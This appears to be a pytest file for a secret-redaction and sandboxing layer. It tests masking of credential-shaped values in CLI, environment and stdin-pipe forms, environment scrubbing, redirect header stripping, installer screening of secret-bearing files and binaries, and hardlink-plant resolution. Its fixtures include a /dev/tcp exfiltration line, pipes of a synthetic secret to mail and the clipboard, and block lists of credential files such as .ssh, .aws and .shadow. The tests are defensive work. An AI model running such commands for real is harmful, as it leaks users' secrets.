"""Prod19 lane D holdouts: adversarial latency/security.

Synthetic fixtures only (split literals, no real secret),
no PC, no voice, no sends.  Defects pinned here:

- CLI/env credential grammar next families: redis-cli
  SET/HSET/SETEX positionals, bwrap --setenv / firejail
  --env / systemd-run Environment property, env-prefix
  wrappers (nohup/doas/timeout/nice and kin) and the
  bare shell ``KEY=value command`` prefix, build/deploy
  frames (ansible -e, cmake/mvn/java -D, gradle -P,
  dotnet -p:, pulumi config set, cdk -c, serverless
  --param, sam --parameter-overrides, gcloud
  --set-env-vars, eb setenv, kustomize --from-literal,
  argo/tekton -p) under an innocuous key with a
  credential-shaped value; benign enabled/region
  values stay clean.  The prod18 doas pattern was
  dead: its gate tuple named no literal from the
  pattern, so the lane never opened.
- Stdin consumers next families: ssh-add, kubectl
  create secret --from-file=/dev/stdin, vault
  key=- read the piped value whole; grep/paste/
  column/nl/bzip2/iconv/shuf/expand transform
  pipes, clipboard (xclip/xsel/wl-copy/pbcopy/
  clip.exe), notify/log/mail/print/schedule/render/
  speech sinks, archive/backup stdin (cpio/tar -T -/
  zip -/7z -si/restic --stdin/borg create -) and
  /dev/tcp redirect exfiltration print, file, send
  or speak it (credential-shaped only for the
  transform/sink families: echoed hello stays
  usable), in pipe, here-string, heredoc and
  cat-heredoc forms.
- Assignment/flag identity/health/financial stems
  (birthplace/hometown/marital/blood/asthma/
  diabetes/cancer/surgery/depression/expenses/loan/
  kyc/dependent/household/marksheet/transcript/
  cgpa/hostel/family kin/symptoms/treatment/
  foreclosure/escrow/annuity/inheritance/probate/
  dna/genome/diagnosis/prescription and kin) and
  restricted compound tails (blood-type/
  blood-pressure/heart-rate/family-member-name/
  marksheet-number) leaked; metadata tails and
  ordinary-word neighbours stay clean.
- Redaction latency: distinct-key pastes paid lock
  round-trips, camel/key-clean regexes and leet
  translation per key; repeated new CLI/stdin/stem
  shapes and distinct-key/label pastes stay inside
  the unchanged 2.0s budget.
- Subprocess env: Kerberos/cache/plugin locators,
  OTEL_/KRB5_/SASL_ prefix families, BOOTCLASSPATH/
  TF_DATA_DIR and the identity/health/financial
  bare+suffix families survived extra_keep;
  toolchain homes stay.
- SSRF redirect: next identity/health/financial and
  service-principal headers, compact spellings
  included, rode cross-origin; ordinary-word
  marker heads (cancerous/sonata/wifely/ranked/
  hostelry) stay.
- Installer: identity/health/financial stems,
  credential-cache/session/cloud suffixes and
  tool-state dirs shipped; brotli, raw-deflate and
  LZMA-alone metadata embedded in media (the
  prod18-d residuals), snappy/lzop frames, an
  unparseable MZ judged by magic alone, and
  ELF/Mach-O overlays past the last segment/section
  (code-signature blob excluded) shipped under the
  binary exemption.
- Which: the truncated cwd scan trusted st_nlink,
  which a host may report as 1 for a real hardlink;
  a plant past the breadth bound or below the depth
  bound now refuses by targeted identity search,
  and a clean tool in the same huge cwd resolves.
"""
import errno
import lzma
import os
import struct
import time
import zlib
from pathlib import Path

import pytest

V = "Xq7!" + "zebra9Kite"


def _masked(text):
    from friday.secrets_text import contains_secret, redact
    return contains_secret(text) and V not in redact(text)


def _clean(text):
    from friday.secrets_text import contains_secret, redact
    return not contains_secret(text) and redact(text) == text


def _link_planted(planted, target, staging_dir):
    """Hardlink ``planted`` to ``target``, genuinely.

    Some hosts refuse link creation from a very deep
    path with EXDEV even inside one filesystem
    (suite56: an 80-deep plant on this VM's workspace
    filesystem), and renaming the deep file back to a
    shallow path is EXDEV too, although creating the
    directories and renaming a shallow file down into
    the deep path both work.  The plant must stay a
    real hardlink -- same inode, real link count -- or
    the truncated-scan refusal proves nothing, so on
    EXDEV the plant is recreated at a shallow staging
    path with the same content and mode, linked there,
    and renamed down into place.  Any other link
    error is a real setup failure.
    """
    try:
        os.link(planted, target)
        return
    except OSError as exc:
        if exc.errno != errno.EXDEV:
            raise
    import stat as _stat
    data = planted.read_bytes()
    mode = _stat.S_IMODE(os.stat(planted).st_mode)
    planted.unlink()
    staged = staging_dir / (planted.name + ".staged")
    staged.write_bytes(data)
    staged.chmod(mode)
    try:
        os.link(staged, target)
    finally:
        os.rename(staged, planted)


@pytest.mark.parametrize("form", [
    "redis-cli SET feature {v}",
    "redis-cli HSET feature field {v}",
    "redis-cli SETEX feature 60 {v}",
    "bwrap --setenv FEATURE {v} true",
    "firejail --env=FEATURE={v} true",
    "systemd-run --property=Environment=FEATURE={v} printenv",
    "nohup FEATURE={v} printenv",
    "doas FEATURE={v} printenv",
    "timeout 5 FEATURE={v} printenv",
    "nice FEATURE={v} printenv",
    "FEATURE={v} printenv",
    "FEATURE={v} OTHER=enabled printenv",
    "ansible-playbook -e feature={v} site.yml",
    "cmake -DFEATURE={v} .",
    "mvn -Dfeature={v} test",
    "gradle -Pfeature={v} build",
    "java -Dfeature={v} -jar app.jar",
    "dotnet build -p:Feature={v}",
    "pulumi config set feature {v}",
    "cdk deploy -c feature={v}",
    "serverless deploy --param feature={v}",
    "sam deploy --parameter-overrides feature={v}",
    "gcloud run deploy x --set-env-vars FEATURE={v}",
    "eb setenv FEATURE={v}",
    "kustomize edit set configmap x --from-literal=feature={v}",
    "kubectl create configmap x --from-literal=feature={v}",
    "argo submit -p feature={v} wf.yaml",
    "tekton pipeline start -p feature={v}",
])
def test_cli_env_next_families_masked(form):
    assert _masked(form.format(v=V)), form


@pytest.mark.parametrize("text", [
    "redis-cli SET feature enabled",
    "bwrap --setenv FEATURE enabled true",
    "firejail --env=FEATURE=enabled true",
    "nohup FEATURE=enabled printenv",
    "FEATURE=enabled printenv",
    "DEBUG=1 npm test",
    "config FEATURE=" + V + " printenv",
    "ansible-playbook -e feature=enabled site.yml",
    "cmake -DREGION=eu .",
    "mvn -DskipTests=true test",
    "gradle -Pfeature=enabled build",
    "pulumi config set region eu",
    "cdk deploy -c feature=enabled",
    "gcloud run deploy x --set-env-vars FEATURE=enabled",
    "kustomize edit set configmap x --from-literal=feature=enabled",
])
def test_cli_env_next_benign_clean(text):
    # The mid-line config assignment is not a shell
    # env prefix; it stays exactly as written.
    if text.startswith("config "):
        from friday.secrets_text import redact
        assert redact(text) == text, text
        return
    assert _clean(text), text


@pytest.mark.parametrize("text", [
    "echo {v} | kubectl create secret generic x --from-file=feature=/dev/stdin",
    "echo {v} | ssh-add -",
    "echo {v} | grep .",
    "echo {v} | paste -sd,",
    "echo {v} | column -t",
    "echo {v} | nl",
    "echo {v} | bzip2",
    "echo {v} | iconv -f utf-8 -t utf-16",
    "echo {v} | shuf",
    "echo {v} | expand",
    "echo {v} > /dev/tcp/example.com/9000",
    "echo {v} | cpio -o",
    "echo {v} | tar cf out.tar -T -",
    "echo {v} | zip out.zip -",
    "echo {v} | 7z a -si out.7z",
    "echo {v} | restic backup --stdin",
    "echo {v} | borg create repo::x -",
    "echo {v} | vault kv put secret/app feature=-",
    "echo {v} | xclip",
    "echo {v} | xsel",
    "echo {v} | wl-copy",
    "echo {v} | pbcopy",
    "echo {v} | clip.exe",
    "echo {v} | notify-send",
    "echo {v} | logger",
    "echo {v} | systemd-cat",
    "echo {v} | wall",
    "echo {v} | mail bob@example.com",
    "echo {v} | sendmail bob@example.com",
    "echo {v} | crontab -",
    "echo {v} | at now",
    "echo {v} | lp",
    "echo {v} | pandoc -o out.pdf",
    "echo {v} | qrencode -o out.png",
    "echo {v} | espeak --stdin",
    "xclip <<< {v}",
    "grep . <<< {v}",
    "ssh-add - <<< {v}",
    "cat <<EOF | xclip\n{v}\nEOF",
    "cat <<EOF | grep .\n{v}\nEOF",
    "xclip <<EOF\n{v}\nEOF",
    "grep . <<EOF\n{v}\nEOF",
])
def test_stdin_next_consumers_masked(text):
    assert _masked(text.format(v=V)), text


@pytest.mark.parametrize("text", [
    "echo hello | grep x",
    "echo hello | xclip",
    "echo hello | zip out.zip -",
    "echo hello | mail bob@example.com",
    "echo hello | notify-send",
    "echo hello | column -t",
    "cat <<EOF\nhello world\nEOF",
])
def test_stdin_next_benign_clean(text):
    assert _clean(text), text


_ASSIGN_NEXT = [
    "BIRTHPLACE", "HOMETOWN", "MARITAL", "DIVORCED",
    "WIDOW", "WIDOWER", "BLOOD", "ASTHMA", "DIABETES",
    "CANCER", "SURGERY", "DEPRESSION", "ANXIETY",
    "ADDICTION", "SMOKING", "ALCOHOL", "EXPENSES",
    "LOAN", "OVERDRAFT", "ARREARS", "KYC", "DEPENDENT",
    "HOUSEHOLD", "ROLL", "MARKSHEET", "TRANSCRIPT",
    "CGPA", "PERCENTILE", "HOSTEL", "COUSIN", "UNCLE",
    "AUNT", "NEPHEW", "NIECE", "GRANDPARENT",
    "GRANDFATHER", "GRANDMOTHER", "WIFE", "HUSBAND",
    "DAUGHTER", "SON", "BROTHER", "SISTER", "FAMILY",
    "RELATIVE", "SYMPTOMS", "TREATMENT",
    "IMMUNIZATION", "MENSTRUAL", "FERTILITY",
    "INSULIN", "DIALYSIS", "CHEMOTHERAPY", "BIOPSY",
    "PROGNOSIS", "REMISSION", "FORECLOSURE",
    "GARNISHMENT", "LIEN", "ESCROW", "ANNUITY",
    "ROYALTIES", "COMMISSION", "OVERTIME", "GRATUITY",
    "PROVIDENT", "SEVERANCE", "UNEMPLOYMENT",
    "WELFARE", "INHERITANCE", "TESTAMENT", "PROBATE",
    "COORDINATES", "ALTITUDE", "DNA", "GENOME",
    "GENOTYPE", "BLOODTYPE", "BLOODPRESSURE",
    "HEARTRATE", "PULSE", "HEMOGLOBIN", "CREATININE",
    "BILIRUBIN", "PLATELET", "DIAGNOSIS",
    "PRESCRIPTION",
    "BLOOD_TYPE", "BLOOD_PRESSURE", "HEART_RATE",
    "FAMILY_MEMBER_NAME", "MARKSHEET_NUMBER",
    "TRANSCRIPT_NUMBER", "KYC_NUMBER",
    "DEPENDENT_NAME", "HOUSEHOLD_NUMBER",
    "WIFE_NAME", "HUSBAND_NAME", "DAUGHTER_NAME",
    "FOO_BIRTHPLACE", "FOO_DIABETES", "FOO_LOAN",
    "FOO_WIFE", "FOO_FAMILY", "FOO_DNA",
    "BIRTHPLACE2", "DIABETES2", "LOAN2",
]


@pytest.mark.parametrize("key", _ASSIGN_NEXT)
def test_assignment_next_masked(key):
    assert _masked(key + "=" + V), key
    assert _masked(
        "tool --" + key.lower().replace("_", "-")
        + " " + V), key
    assert _masked(
        "tool --" + key.lower().replace("_", "-")
        + "=" + V), key


@pytest.mark.parametrize("text", [
    "insurance_type=health",
    "blood_donation=drive",
    "family_tree=demo",
    "cancer_research=demo",
    "diabetes_guide=demo",
    "rank_order=demo",
    "game_rate=10",
    "hostel_type=demo",
    "loan_period=monthly",
    "tool --insurance-type health",
    "tool --game-rate 10",
    "tool --rank-order demo",
])
def test_assignment_next_benign_kept(text):
    assert _clean(text), text


def test_redact_repeat_next_shapes_fast():
    from friday.secrets_text import redact
    redact("password: " + V)  # warm caches/compile
    for unit, count in (
            ("echo synthetic123 | xclip ", 3000),
            ("echo synthetic123 | grep x ", 3000),
            ("echo synthetic123 | notify-send ", 3000),
            ("tool --birthplace synthetic123 ", 4000),
            ("bwrap --setenv FEATURE synthetic123 true ",
             2000),
            ("ansible-playbook -e feature=synthetic123 "
             "site.yml ", 1500),
            ("timeout 5 FEATURE=synthetic123 printenv ",
             3000),
            ("FEATURE=synthetic123 printenv ", 3000),
            ("vault write secret/app ", 5000),
            ("echo hello | wall ", 3000),
            ("join a b ", 5000),
            ("comm a b ", 5000)):
        text = unit * count
        start = time.perf_counter()
        redact(text)
        assert time.perf_counter() - start < 2.0, unit
    # Distinct-key/label pastes: per-key judgement is
    # lock-free on memo hits and skips camel/key-clean/
    # leet work plain ASCII keys cannot need.
    for text in (
            " ".join(f"BIRTHPLACE{i}=value{i}"
                     for i in range(6000)),
            " ".join(f"FEATURE{i}=value{i}"
                     for i in range(8000)),
            " ".join(f"tool --birthplace{i} value{i}"
                     for i in range(4000)),
            " ".join(f"password{i}: value{i}"
                     for i in range(4000)),
            " ".join(
                f"ansible-playbook -e feature{i}=value{i} "
                "site.yml" for i in range(2000))):
        start = time.perf_counter()
        redact(text)
        assert time.perf_counter() - start < 2.0


def test_env_next_families_blocked_toolchain_kept():
    from friday.bounded_subprocess import (
        GUI_ENV_KEEP, scrubbed_env)
    blocked = [
        "FOO_KEYTAB", "FOO_CCNAME", "FOO_TICKET_CACHE",
        "FOO_CREDENTIAL_CACHE", "FOO_TOKEN_CACHE",
        "FOO_AUTH_CACHE", "FOO_SESSION_FILE",
        "FOO_RCFILE", "FOO_INIT_FILE",
        "FOO_STARTUP_FILE", "FOO_PLUGIN_DIR",
        "FOO_EXTENSION_DIR", "FOO_MODULE_DIR",
        "FOO_ADDON_DIR", "FOO_HOOKS_DIR",
        "OTEL_RESOURCE_ATTRIBUTES", "SASL_MECH_LIST",
        "BOOTCLASSPATH", "TF_DATA_DIR", "KRB5CCNAME",
        "KRB5_CONFIG", "BIRTHPLACE", "HOMETOWN",
        "MARITAL", "BLOOD", "ASTHMA", "DIABETES",
        "CANCER", "SURGERY", "DEPRESSION", "EXPENSES",
        "LOAN", "OVERDRAFT", "ARREARS", "KYC",
        "DEPENDENT", "HOUSEHOLD", "MARKSHEET",
        "TRANSCRIPT", "CGPA", "HOSTEL", "WIFE",
        "HUSBAND", "DAUGHTER", "SON", "BROTHER",
        "SISTER", "FAMILY", "RELATIVE", "SYMPTOMS",
        "TREATMENT", "INSULIN", "FORECLOSURE",
        "ESCROW", "ANNUITY", "INHERITANCE", "PROBATE",
        "DNA", "GENOME", "DIAGNOSIS", "PRESCRIPTION",
        "FOO_BIRTHPLACE", "FOO_DIABETES", "FOO_LOAN",
        "FOO_WIFE", "FOO_FAMILY", "FOO_DNA",
        "WIFE_NAME", "MARKSHEET_NUMBER",
    ]
    keep = [
        "REQUEST_ID", "TRACE_ID", "BUILD_ID",
        "CARGO_HOME", "JAVA_HOME", "GEM_HOME",
        "COMPOSER_HOME", "VIRTUAL_ENV", "FOO_HOME",
        "SERVICE_NAME", "NODE_PATH", "GOPATH",
        "ANDROID_HOME", "XDG_CONFIG_HOME",
    ]
    source = {name: "/tmp/x" for name in blocked + keep}
    source["PATH"] = "/usr/bin"
    source["DISPLAY"] = ":0"
    env = scrubbed_env(
        source=source,
        extra_keep=blocked + keep + list(GUI_ENV_KEEP))
    for name in blocked:
        assert name not in env, name
    for name in keep:
        assert env.get(name) == "/tmp/x", name
    assert env.get("DISPLAY") == ":0"


def test_redirect_strips_next_headers():
    from friday.safety.web_fetch import _redirect_next
    gone = [
        "X-Birthplace", "X-Hometown", "X-Marital",
        "X-Blood", "X-Asthma", "X-Diabetes", "X-Cancer",
        "X-Surgery", "X-Depression", "X-Expenses",
        "X-Loan", "X-Overdraft", "X-Arrears", "X-Kyc",
        "X-Dependent", "X-Household", "X-Marksheet",
        "X-Transcript", "X-Cgpa", "X-Hostel", "X-Wife",
        "X-Husband", "X-Daughter", "X-Son", "X-Brother",
        "X-Sister", "X-Family", "X-Relative",
        "X-Symptoms", "X-Treatment", "X-Insulin",
        "X-Foreclosure", "X-Escrow", "X-Annuity",
        "X-Inheritance", "X-Probate", "X-Dna",
        "X-Genome", "X-Diagnosis", "X-Prescription",
        "X-Blood-Type", "X-Blood-Pressure",
        "X-Heart-Rate",
        "X-Keycdn", "X-Bunnycdn", "X-Tencent",
        "X-Algolia", "X-Typesense", "X-Meilisearch",
        "X-Pinecone", "X-Weaviate", "X-Appwrite",
        "X-Pocketbase", "X-Parse", "X-OneLogin",
        "X-Ping", "X-Forgerock", "X-Keycloak",
        "X-Appveyor", "X-Buildkite", "X-Drone",
        "X-Argo", "X-Flux", "X-Pulumi", "X-Chef",
        "X-Puppet", "X-Paytm", "X-Phonepe", "X-Gpay",
        "X-N26", "X-Monzo", "X-Starling",
        "XBirthplace", "XDiabetes", "XFamily",
        "XKeycdn", "XTencent", "XAlgolia",
        "XPinecone", "XAppwrite", "XOneLogin",
        "XKeycloak", "XAppveyor", "XBuildkite",
        "XPulumi", "XPaytm", "XMonzo",
    ]
    keep = [
        "X-Request-Id", "X-Correlation-Id",
        "Traceparent", "X-Trace-Id", "Accept",
        "Accept-Language", "User-Agent", "Content-Type",
        "Cache-Control", "X-Api-Version",
        "X-Client-Version", "X-Platform", "ETag",
        "X-Rank", "X-Familytree",
        # Ordinary-word marker heads stay.
        "X-Cancerous", "X-Sonata", "X-Wifely",
        "X-Ranked", "X-Hostelry", "X-Taxonomy",
        "X-Slackware", "X-Discordant", "X-Striper",
        "X-Secretary", "X-Tokenizer", "X-Balanced",
        "X-Hospitality",
    ]
    headers = {name: "v" for name in gone + keep}
    _url, _method, _body, kept = _redirect_next(
        "https://example.com/a", "GET", None, headers,
        302, "https://other.example/b")
    for name in gone:
        assert name not in kept, name
    for name in keep:
        assert name in kept, name


def _installer():
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "build_installer_prod19",
        Path(__file__).resolve().parents[2]
        / "scripts" / "build_installer.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_installer_next_forbidden_names():
    bi = _installer()
    stems = [
        "birthplace", "hometown", "marital", "divorced",
        "widow", "widower", "blood", "asthma",
        "diabetes", "cancer", "surgery", "depression",
        "anxiety", "addiction", "smoking", "alcohol",
        "expenses", "loan", "overdraft", "arrears",
        "kyc", "dependent", "household", "roll",
        "marksheet", "transcript", "cgpa",
        "percentile", "hostel", "cousin", "uncle",
        "aunt", "nephew", "niece", "grandparent",
        "grandfather", "grandmother", "wife",
        "husband", "daughter", "son", "brother",
        "sister", "family", "relative", "symptoms",
        "treatment", "immunization", "menstrual",
        "fertility", "insulin", "dialysis",
        "chemotherapy", "biopsy", "prognosis",
        "remission", "foreclosure", "garnishment",
        "lien", "escrow", "annuity", "royalties",
        "commission", "overtime", "gratuity",
        "provident", "severance", "unemployment",
        "welfare", "inheritance", "testament",
        "probate", "coordinates", "altitude", "dna",
        "genome", "genotype", "bloodtype",
        "bloodpressure", "heartrate", "pulse",
        "hemoglobin", "creatinine", "bilirubin",
        "platelet", "diagnosis", "prescription",
    ]
    for stem in stems:
        assert bi._forbidden_shipped(
            (stem + ".txt",)), stem
    suffixes = [
        ".ccache", ".ticket", ".credentials", ".token",
        ".session", ".cookie", ".passwd", ".shadow",
        ".htpasswd", ".pgpass", ".aws", ".azure",
        ".gcloud", ".kube", ".docker", ".ssh",
        ".gnupg", ".rds", ".rdata", ".dta", ".sas7bdat",
    ]
    for suffix in suffixes:
        assert bi._forbidden_shipped(
            ("a" + suffix,)), suffix
    dirs = [
        ".vagrant", ".consul", ".vault", ".nomad",
        ".etcd", ".redis", ".mongo", ".postgres",
        ".mysql", ".sqlite", ".doppler", ".infisical",
        ".chamber", ".sops", ".age", ".minisign",
        ".cosign", ".sigstore", ".keybase",
        ".bitwarden", ".keepass", ".tailscale",
        ".wireguard", ".openvpn", ".tor", ".ipfs",
        ".rclone", ".restic", ".borg", ".kopia",
        ".duplicati",
    ]
    for directory in dirs:
        assert bi._forbidden_shipped(
            (directory, "foo")), directory
    for name in ("notes.txt", "cancer-research.txt",
                 "diabetes-guide.txt", "family-tree.txt",
                 "blood-donation.txt", "rank-order.txt",
                 "data.csv", "certs/foo", "media/foo",
                 "readme.md"):
        assert not bi._forbidden_shipped(
            tuple(name.split("/"))), name


def _raw_deflate(data):
    compressor = zlib.compressobj(
        9, zlib.DEFLATED, -15)
    return compressor.compress(data) + compressor.flush()


def test_installer_nomagic_embedded_metadata(tmp_path):
    bi = _installer()
    secret = b"password: " + b"Xq7!" + b"zebra9Kite"
    plain = b"x " * 500 + secret
    clean = b"x " * 500 + b"a sunny day"
    cases = [
        # Raw deflate / LZMA-alone at a container
        # boundary, and LZMA-alone buried by offset.
        ("a.jpg", b"\xff\xd8" + _raw_deflate(plain)
         + b"\xff\xd9", True),
        ("b.jpg", b"\xff\xd8" + _raw_deflate(clean)
         + b"\xff\xd9", False),
        ("c.jpg", b"\xff\xd8" + lzma.compress(
            plain, format=lzma.FORMAT_ALONE)
         + b"\xff\xd9", True),
        ("d.jpg", b"\xff\xd8" + lzma.compress(
            clean, format=lzma.FORMAT_ALONE)
         + b"\xff\xd9", False),
        ("e.jpg", b"\xff\xd8" + b"\x00" * 5000
         + lzma.compress(plain, format=lzma.FORMAT_ALONE)
         + b"\xff\xd9", True),
        # Snappy-framing / lzop frames have no stdlib
        # reader and fail closed like zstd/lz4.
        ("f.jpg", b"\xff\xd8\xff\x06\x00\x00sNaPpY"
         + _raw_deflate(clean) + b"\xff\xd9", True),
        ("g.jpg", b"\xff\xd8\x89LZO\x00\r\n\x1a\n"
         + _raw_deflate(clean) + b"\xff\xd9", True),
        # Clean entropy media is not flagged by the
        # permissive brotli/raw-deflate candidates.
        ("h.jpg", b"\xff\xd8" + bytes(
            (i * 167 + 13) % 256 for i in range(65536))
         + b"\xff\xd9", False),
    ]
    for name, data, expected in cases:
        path = tmp_path / name
        path.write_bytes(data)
        assert bi._content_has_secret(path) is expected, \
            name


def test_installer_brotli_embedded_metadata(tmp_path):
    brotli = pytest.importorskip("brotli")
    bi = _installer()
    secret = b"password: " + b"Xq7!" + b"zebra9Kite"
    plain = b"x " * 500 + secret
    clean = b"x " * 500 + b"a sunny day"
    segment = b"Exif\x00\x00" + brotli.compress(plain)
    segment_clean = b"Exif\x00\x00" + brotli.compress(
        clean)
    cases = [
        ("a.jpg", b"\xff\xd8" + brotli.compress(plain)
         + b"\xff\xd9", True),
        ("b.jpg", b"\xff\xd8" + brotli.compress(clean)
         + b"\xff\xd9", False),
        # Inside a JPEG APP1 segment, past its
        # identifier: a container-boundary start.
        ("c.jpg", b"\xff\xd8\xff\xe1"
         + struct.pack(">H", len(segment) + 2)
         + segment + b"\xff\xd9", True),
        ("d.jpg", b"\xff\xd8\xff\xe1"
         + struct.pack(">H", len(segment_clean) + 2)
         + segment_clean + b"\xff\xd9", False),
        # Appended past the JPEG trailer.
        ("e.jpg", b"\xff\xd8\xff\xd9"
         + brotli.compress(plain), True),
    ]
    for name, data, expected in cases:
        path = tmp_path / name
        path.write_bytes(data)
        assert bi._content_has_secret(path) is expected, \
            name


def _elf64():
    head = bytearray(64)
    head[0:4] = b"\x7fELF"
    head[4] = 2
    head[5] = 1
    head[6] = 1
    struct.pack_into("<H", head, 16, 3)
    struct.pack_into("<H", head, 18, 62)
    struct.pack_into("<H", head, 52, 64)
    return bytes(head)


def _macho64(commands=b"", ncmds=0):
    return struct.pack(
        "<IiiIIII", 0xFEEDFACF, 0x01000007, 3, 6,
        ncmds, len(commands), 0) + b"\x00\x00\x00\x00" \
        + commands


def test_installer_unparseable_and_exec_overlay(tmp_path):
    bi = _installer()
    secret = b"password: " + b"Xq7!" + b"zebra9Kite"
    plain = b"x " * 500 + secret
    sig_command = struct.pack("<II", 0x1D, 16) \
        + struct.pack("<II", 48, 64)
    signed = _macho64(sig_command, ncmds=1)
    fat = struct.pack(">II", 0xCAFEBABE, 1) \
        + struct.pack(">IIIII", 0x01000007, 3, 28, 32, 0) \
        + _macho64()
    cases = [
        # Unparseable MZ judged whole, not by magic;
        # label prose still ships.
        ("a.exe", b"MZ" + b"\x00" * 100 + secret, True),
        ("b.exe", b"MZ" + b"\x00" * 100
         + b"password field required", False),
        ("c.exe", b"MZ" + b"\x00" * 100
         + zlib.compress(plain), True),
        # ELF overlay past the header, plain and
        # compressed; unparseable ELF judged whole.
        ("a.so", _elf64() + secret, True),
        ("b.so", _elf64() + b"a sunny day", False),
        ("c.so", b"\x7fELF" + b"\x00" * 20 + secret,
         True),
        ("d.so", _elf64() + zlib.compress(plain), True),
        # Mach-O overlay; code-signature blob is the
        # legitimate resident and is excluded, bytes
        # past it are overlay again.
        ("a.dylib", _macho64() + secret, True),
        ("b.dylib", _macho64() + b"a sunny day", False),
        ("c.dylib", b"\xcf\xfa\xed\xfe" + b"\x00" * 10
         + secret, True),
        ("d.dylib", signed + secret
         + b"\x00" * (64 - len(secret)), False),
        ("e.dylib", signed + b"\x00" * 64 + secret,
         True),
        ("f.dylib", fat, False),
        ("g.dylib", fat + secret, True),
        # Large-file streamed overlay lane.
        ("big.so", _elf64() + b"\x00" * 5000000
         + secret, True),
        ("bigclean.so", _elf64() + b"\x00" * 5000000,
         False),
    ]
    for name, data, expected in cases:
        path = tmp_path / name
        path.write_bytes(data)
        assert bi._content_has_secret(path) is expected, \
            name


def test_which_truncated_scan_ignores_link_count(
        tmp_path, monkeypatch):
    from friday.bounded_subprocess import (
        resolve_executable)
    cwd = tmp_path / "cwd"
    tools = tmp_path / "tools"
    for directory in (cwd, tools):
        directory.mkdir(parents=True, exist_ok=True)
    clean = tools / "clean"
    clean.write_text("x", encoding="utf-8")
    clean.chmod(0o755)
    # Past the 20000-entry breadth bound, and below
    # the depth-64 bound: both truncate the first
    # scan.  A host reporting st_nlink=1 for a real
    # hardlink must not wave either plant through.
    for i in range(20050):
        (cwd / ("f%05d" % i)).write_text(
            "x", encoding="utf-8")
    sub = cwd / "zzsub"
    sub.mkdir()
    planted = sub / "planted"
    planted.write_text("y", encoding="utf-8")
    planted.chmod(0o755)
    _link_planted(planted, tools / "realbreadth", cwd)
    deep = cwd
    for i in range(80):
        deep = deep / ("d%d" % i)
        deep.mkdir()
    deep_planted = deep / "planted"
    deep_planted.write_text("z", encoding="utf-8")
    deep_planted.chmod(0o755)
    # Deep link creation is EXDEV on some hosts even
    # within one filesystem (suite56); the fallback
    # still plants a genuine hardlink, proven by
    # identity before the lying stat below.
    _link_planted(deep_planted, tools / "realdeep", cwd)
    assert os.stat(planted).st_ino == \
        os.stat(tools / "realbreadth").st_ino
    assert os.stat(deep_planted).st_ino == \
        os.stat(tools / "realdeep").st_ino
    real_stat = os.stat

    def lying_stat(path, *args, **kwargs):
        result = real_stat(path, *args, **kwargs)
        fields = list(result)
        fields[3] = 1  # st_nlink always 1
        return os.stat_result(fields)

    monkeypatch.setattr(os, "stat", lying_stat)
    monkeypatch.chdir(cwd)
    assert resolve_executable(
        "realbreadth", env={"PATH": str(tools)}) is None
    assert resolve_executable(
        "realdeep", env={"PATH": str(tools)}) is None
    # A clean singly-linked tool in the same huge
    # cwd still resolves: the identity search
    # completes instead of refusing everything.
    assert resolve_executable(
        "clean", env={"PATH": str(tools)}) == str(clean)
